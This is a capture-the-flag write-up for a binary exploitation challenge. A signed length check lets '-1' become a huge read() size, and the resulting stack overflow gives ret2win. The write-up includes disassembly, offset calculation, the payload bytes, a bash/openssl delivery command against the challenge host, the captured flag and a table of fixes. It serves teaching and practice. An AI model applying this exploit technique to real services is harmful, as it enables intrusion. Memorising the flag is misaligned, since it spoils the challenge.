# Cargo Manifest — Write-up
- **Flag:** BlackHatIndia{s1gn3d_ch3ck_uns1gn3d_r34d_395a8cf8}

- **Category:** Pwn (binary exploitation — signed/unsigned confusion → stack overflow → ret2win)
- **Target:** ncat --ssl l-3f7c81657811455f-8080.cb917a97.tb7.in 443 (plain TCP: nc 212.2.248.41 30220)

## 1. Recon
A "Harbour Freight Office" service over a TLS line. The banner sets the premise:

~~~text
+------------------------------------------+
|  CARGO MANIFEST  v2.2                    |
|  Harbour Freight Office                  |
+------------------------------------------+
MOTD: parcels over 128 bytes are not accepted.
== Cargo Manifest v2.2 ==
1) declare parcel
2) download binary (base64)
3) leave
~~~
The challenge text gives the plan away: "anything declaring more than 128 bytes is turned away" (a size cap) and "somewhere in it lives a routine that releases sealed cargo; nobody ever calls it" (an uncalled win function → ret2win).

Menu option 2 dumps the binary as base64. Decoded:

~~~text
ELF 64-bit LSB executable, x86-64, statically linked, musl libc, not stripped, with debug_info
~~~
Static + unstripped + debug info means the symbol table is intact. The relevant functions:

| Symbol | Address | Role |
|---|---:|---|
| release_cargo | 0x40130b | Win function — prints the FLAG environment variable |
| declare_parcel | 0x401337 | Vulnerable routine |
| main | 0x40142f | Menu loop |
| atoi | 0x40419f | Parses the declared size |
| read | 0x40460f | Overflow primitive |
.text loads at vaddr 0x401010 / file offset 0x1010, so file offset = vaddr − 0x400000 — handy for pulling raw bytes (no ELF-aware objdump was available on the solving host, so functions were dumped with dd + xxd and decoded by hand).

release_cargo loads a global pointer and runs:

~~~c
printf("Manifest sealed. Cargo released: %s", flag_ptr);  exit(0);
~~~
So simply returning into 0x40130b prints the flag. Nothing ever calls it.

## 2. The bug — a signed check guarding an unsigned read
Disassembling declare_parcel:

~~~asm
push   rbp
mov    rbp, rsp
sub    rsp, 0x90                 ; frame
...
lea    rax, [rbp-0x30]
mov    esi, 0x20
call   fgets                    ; read the "declared length" line (max 32 bytes)
lea    rax, [rbp-0x30]
call   atoi                     ; N = atoi(line)   -> SIGNED int
mov    [rbp-4], eax
cmp    dword [rbp-4], 0x80       ; compare N with 128 ...
jle    ok                       ; ... SIGNED (jle). N <= 128 passes
    lea rax, ["...too big..."]
    call puts
    jmp  done
ok:
mov    eax, [rbp-4]
mov    edx, eax                 ; size = N, as 32-bit -> zero-extended into rdx
lea    rax, [rbp-0x90]          ; destination buffer
mov    rsi, rax
mov    edi, 0                   ; fd = stdin
call   read                     ; read(0, buf, size)
~~~

The size cap is cmp 0x80 + jle — a signed comparison. But the same value is handed to read() as its size_t count, which is unsigned.

Declare -1:

As a signed int, -1 <= 128, so the jle branch is taken and the rejection is skipped. The value is then used as a large unsigned read count:

~~~text
mov edx, eax puts 0xFFFFFFFF into the read count.
read(0, buf, 0xFFFFFFFF)
~~~

This is an effectively unbounded write into a 0x90-byte stack buffer. The “128-byte limit” in the MOTD is misdirection; the signed gate never constrained the actual read. (This is the flag text: s1gn3d_ch3ck_uns1gn3d_r34d.)

## 3. Offset to the return address
The destination buffer is [rbp-0x90]. Layout from there:

~~~text
rbp-0x90  buffer start
rbp       saved RBP      -> 0x90  = 144 bytes in
rbp+8     return address -> 0x98  = 152 bytes in
~~~
So 152 bytes of padding, then the return address.

## 4. Two delivery gotchas
(a) One read(), one chunk. The server does a single read() — not a drain loop. A blocking read() returns as soon as the first chunk of data arrives. If the padding and the return address are sent as two separate writes, read() returns after the first (just the 152 padding bytes) and the address lands in a second read that never happens — the overflow writes right up to, but not over, the return slot, and the program returns cleanly to the menu. Fix: send the entire payload as a single write (one cat of a prebuilt binary file).

Separately, the size line and the payload must not be concatenated, or musl's buffered fgets slurps the payload into the FILE buffer where the raw read() can't see it. They're sent with a short delay between them so the payload reaches the kernel only once read() is already blocked on it.

(b) Stack alignment. Entering release_cargo directly via ret leaves rsp 16-byte misaligned at function entry (the ABI expects rsp % 16 == 8). musl's printf then crashes on an aligned SSE access — the process leaves the menu loop but prints nothing. Fix: prepend one ret gadget to eat 8 bytes and realign. A clean ret sits at the tail of declare_parcel:

0x4013dc:  c3    ret
## 5. Exploit
~~~python
payload = b"A"*152 + p64(0x4013dc) + p64(0x40130b)
~~~
Interaction:

1\n → choose "declare parcel"
-1\n → declared length (passes the signed check, becomes a huge read size)
payload → sent as one write; overflows into the return address
Driven with openssl s_client over the TLS port:

~~~bash
# payload.bin = 152*'A' + \xdc\x13\x40...(ret) + \x0b\x13\x40...(release_cargo)
{ printf '1\n'; sleep 2; printf -- '-1\n'; sleep 3; cat payload.bin; sleep 4; } \
  | openssl s_client -quiet -connect l-3f7c81657811455f-8080.cb917a97.tb7.in:443
~~~
Result:

~~~text

> declared length> contents> parcel stored.
Manifest sealed. Cargo released: BlackHatIndia{s1gn3d_ch3ck_uns1gn3d_r34d_395a8cf8}
~~~
## 6. Root cause & fix
| Weakness | Fix |
|---|---|
| Size is validated as a signed int but consumed by read() as an unsigned size_t; a negative declaration passes the cap and becomes a very large read. | Validate the length and enforce bounds before reading. |
| An unbounded read() targets a fixed 0x90-byte stack buffer; the image has no stack canary or PIE. | Cap the read to the buffer size; compile with stack protection, PIE/ASLR, and full RELRO. |
| An uncalled release_cargo routine is a ready-made ret2win target. | Remove debug/win routines and gate the flag behind real authorization. |

Chain: signed ≤ 128 check → declare -1 → unsigned read() size 0xFFFFFFFF → 152-byte stack overflow → ret gadget (realign) → release_cargo → flag.
